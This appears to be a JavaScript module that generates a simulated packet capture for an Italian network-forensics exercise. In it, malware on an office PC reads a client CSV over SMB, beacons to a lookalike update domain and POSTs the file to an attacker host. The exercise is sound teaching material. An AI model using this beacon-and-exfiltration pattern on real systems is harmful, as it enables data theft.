// Cattura di rete dell'attività (docs/redhat_analisi_pacchetti.md §3), ripresa dal mockup docs/mockup/rh_packets.html.
// Campi e Info sono in inglese per entrambe le lingue, come in Wireshark. I pochi testi dentro i pacchetti
// (righe del CSV, pagina meteo, risposte del server) arrivano da texts.js: capture(texts[lang].payload).

export const HOSTS = { r: '192.168.10.1', fs: '192.168.10.5', lena: '192.168.10.15', marco: '192.168.10.22',
                       posta: '198.51.100.20', meteo: '198.51.100.80', evil: '203.0.113.66' };
export const SUSPECT = 33;        // il pacchetto con cui clienti.csv esce dall'ufficio
export const KEYS_STREAM = 3;     // le chiavi recuperate valgono solo per le sessioni del PC di Lena
export const MAC = ip => '02:1a:00:00:00:' + (ip.startsWith('192.168.10.') ? ip.split('.')[3].padStart(2, '0') : '01');

const ROWS = [
  'Rossi Arredi;amministrazione@rossi-arredi.example;IT00X0000000000000000000001',
  'Bianchi Forni;info@bianchiforni.example;IT00X0000000000000000000002',
  'Studio Verdi;segreteria@studioverdi.example;IT00X0000000000000000000003',
  'Gallo Trasporti;contabilita@gallotrasporti.example;IT00X0000000000000000000004',
  'Neri Ottica;negozio@neriottica.example;IT00X0000000000000000000005',
];
const http = (head, body = '') => head.join('\r\n') + (body ? `\r\nContent-Length: ${body.length}` : '') + '\r\n\r\n' + body;

export function capture(p) {
  const H = HOSTS, PK = [];
  const CSV = [p.csvHeader, ...ROWS].join('\r\n') + '\r\n';
  const BEACON = http(['GET /ordini?pc=PC15 HTTP/1.1', 'Host: ve1lutina-update.example']);
  const WAIT = http(['HTTP/1.1 200 OK', 'Content-Type: text/plain'], p.wait);

  const pk = (t, src, dst, proto, len, info, x = {}) => PK.push({ no: PK.length + 1, t, src, dst, proto, len, info, ...x });
  const tcp = (t, src, dst, sp, dp, stream, flags, len, info) =>
    pk(t, src, dst, 'TCP', len, `${sp} → ${dp} [${flags}] ${info}`, { l4: 'tcp', sp, dp, stream, flags });
  const tls = (t, src, dst, sp, dp, stream, len, info, t2) => pk(t, src, dst, 'TLSv1.3', len, info, { l4: 'tcp', sp, dp, stream, tls: t2 });
  const dns = (t, src, dst, sp, dp, id, q, a) => pk(t, src, dst, 'DNS', a ? 101 : 85,
    `Standard query ${a ? 'response ' : ''}${id} A ${q}${a ? ' A ' + a : ''}`, { l4: 'udp', sp, dp, dns: { id, q, a } });
  const arp = (t, from, to, ask, op) => op === 'request'
    ? pk(t, MAC(from), 'Broadcast', 'ARP', 42, `Who has ${ask}? Tell ${from}`, { arp: { op, smac: MAC(from), sip: from, tip: ask } })
    : pk(t, MAC(from), MAC(to), 'ARP', 42, `${from} is at ${MAC(from)}`, { arp: { op, smac: MAC(from), sip: from, tip: to } });
  const smb = (t, src, dst, sp, dp, len, cmd, info, data) =>
    pk(t, src, dst, 'SMB2', len, info, { l4: 'tcp', sp, dp, stream: 2, smb: { cmd, file: 'clienti.csv', data } });

  // Marco apre la posta (flusso 0)
  arp(0.000000, H.marco, null, H.r, 'request');
  arp(0.000412, H.r, H.marco, null, 'reply');
  dns(0.001203, H.marco, H.r, 53211, 53, '0x1a2b', 'posta.vellutina.example');
  dns(0.013880, H.r, H.marco, 53, 53211, '0x1a2b', 'posta.vellutina.example', H.posta);
  tcp(0.014501, H.marco, H.posta, 50112, 443, 0, 'SYN', 74, 'Seq=0 Win=64240 Len=0 MSS=1460');
  tcp(0.041220, H.posta, H.marco, 443, 50112, 0, 'SYN, ACK', 74, 'Seq=0 Ack=1 Win=65160 Len=0 MSS=1460');
  tcp(0.041390, H.marco, H.posta, 50112, 443, 0, 'ACK', 66, 'Seq=1 Ack=1 Win=64240 Len=0');
  tls(0.042010, H.marco, H.posta, 50112, 443, 0, 583, 'Client Hello (SNI=posta.vellutina.example)', { kind: 'hello', sni: 'posta.vellutina.example' });
  tls(0.070551, H.posta, H.marco, 443, 50112, 0, 1514, 'Server Hello, Change Cipher Spec, Application Data', { kind: 'server' });
  tls(0.071002, H.posta, H.marco, 443, 50112, 0, 1514, 'Application Data', { kind: 'app' });
  tcp(0.071240, H.marco, H.posta, 50112, 443, 0, 'ACK', 66, 'Seq=518 Ack=2897 Win=64128 Len=0');
  // Lena guarda il meteo, in HTTP in chiaro (flusso 1)
  dns(12.400118, H.lena, H.r, 53388, 53, '0x3c4d', 'meteo-oggi.example');
  dns(12.411902, H.r, H.lena, 53, 53388, '0x3c4d', 'meteo-oggi.example', H.meteo);
  tcp(12.412530, H.lena, H.meteo, 50340, 80, 1, 'SYN', 74, 'Seq=0 Win=64240 Len=0 MSS=1460');
  tcp(12.440117, H.meteo, H.lena, 80, 50340, 1, 'SYN, ACK', 74, 'Seq=0 Ack=1 Win=65160 Len=0 MSS=1460');
  tcp(12.440260, H.lena, H.meteo, 50340, 80, 1, 'ACK', 66, 'Seq=1 Ack=1 Win=64240 Len=0');
  pk(12.441003, H.lena, H.meteo, 'HTTP', 412, 'GET /oggi HTTP/1.1', { l4: 'tcp', sp: 50340, dp: 80, stream: 1,
    http: http(['GET /oggi HTTP/1.1', 'Host: meteo-oggi.example', 'User-Agent: Mozilla/5.0', 'Accept: text/html']) });
  pk(12.468740, H.meteo, H.lena, 'HTTP', 731, 'HTTP/1.1 200 OK  (text/html)', { l4: 'tcp', sp: 80, dp: 50340, stream: 1,
    http: http(['HTTP/1.1 200 OK', 'Content-Type: text/html'], p.weather) });
  tcp(12.468901, H.lena, H.meteo, 50340, 80, 1, 'ACK', 66, 'Seq=347 Ack=666 Win=64128 Len=0');
  // il malware legge clienti.csv dal file server (flusso 2)
  smb(31.020044, H.lena, H.fs, 50410, 445, 182, 'Create Request', 'Create Request File: clienti.csv');
  smb(31.021390, H.fs, H.lena, 445, 50410, 210, 'Create Response', 'Create Response File: clienti.csv');
  smb(31.022011, H.lena, H.fs, 50410, 445, 171, 'Read Request', 'Read Request Len:389 Off:0 File: clienti.csv');
  smb(31.023870, H.fs, H.lena, 445, 50410, 1414, 'Read Response', 'Read Response', CSV);
  // connessione al server dell'attaccante (flusso 3)
  dns(41.200310, H.lena, H.r, 53390, 53, '0x5e6f', 've1lutina-update.example');
  dns(41.214552, H.r, H.lena, 53, 53390, '0x5e6f', 've1lutina-update.example', H.evil);
  tcp(41.215120, H.lena, H.evil, 51234, 8443, 3, 'SYN', 74, 'Seq=0 Win=64240 Len=0 MSS=1460');
  tcp(41.298634, H.evil, H.lena, 8443, 51234, 3, 'SYN, ACK', 74, 'Seq=0 Ack=1 Win=65160 Len=0 MSS=1460');
  tcp(41.298801, H.lena, H.evil, 51234, 8443, 3, 'ACK', 66, 'Seq=1 Ack=1 Win=64240 Len=0');
  tls(41.299420, H.lena, H.evil, 51234, 8443, 3, 583, 'Client Hello (SNI=ve1lutina-update.example)', { kind: 'hello', sni: 've1lutina-update.example' });
  tls(41.382115, H.evil, H.lena, 8443, 51234, 3, 1290, 'Server Hello, Change Cipher Spec, Application Data', { kind: 'server' });
  tls(42.001877, H.lena, H.evil, 51234, 8443, 3, 154, 'Application Data', { kind: 'app', plain: BEACON });
  tls(42.083120, H.evil, H.lena, 8443, 51234, 3, 112, 'Application Data', { kind: 'app', plain: WAIT });
  tls(97.481006, H.lena, H.evil, 51234, 8443, 3, 1414, 'Application Data', { kind: 'app',
    plain: http(['POST /raccolta HTTP/1.1', 'Host: ve1lutina-update.example', 'Content-Type: text/csv'], CSV) });
  tls(97.563120, H.evil, H.lena, 8443, 51234, 3, 117, 'Application Data', { kind: 'app', plain: http(['HTTP/1.1 200 OK', 'Content-Type: text/plain'], p.received) });
  tcp(97.563410, H.lena, H.evil, 51234, 8443, 3, 'ACK', 66, 'Seq=1916 Ack=418 Win=64128 Len=0');
  tls(98.102230, H.marco, H.posta, 50112, 443, 0, 189, 'Application Data', { kind: 'app' });
  tls(98.130874, H.posta, H.marco, 443, 50112, 0, 1514, 'Application Data', { kind: 'app' });
  tcp(98.131002, H.marco, H.posta, 50112, 443, 0, 'ACK', 66, 'Seq=641 Ack=5793 Win=64128 Len=0');
  tls(102.003114, H.lena, H.evil, 51234, 8443, 3, 154, 'Application Data', { kind: 'app', plain: BEACON });
  tls(102.085009, H.evil, H.lena, 8443, 51234, 3, 112, 'Application Data', { kind: 'app', plain: WAIT });
  arp(120.400212, H.marco, null, H.fs, 'request');
  arp(120.400631, H.fs, H.marco, null, 'reply');
  tls(162.004201, H.lena, H.evil, 51234, 8443, 3, 154, 'Application Data', { kind: 'app', plain: BEACON });
  tls(162.086330, H.evil, H.lena, 8443, 51234, 3, 112, 'Application Data', { kind: 'app', plain: WAIT });
  tcp(162.086512, H.lena, H.evil, 51234, 8443, 3, 'ACK', 66, 'Seq=2016 Ack=584 Win=64128 Len=0');
  return PK;
}
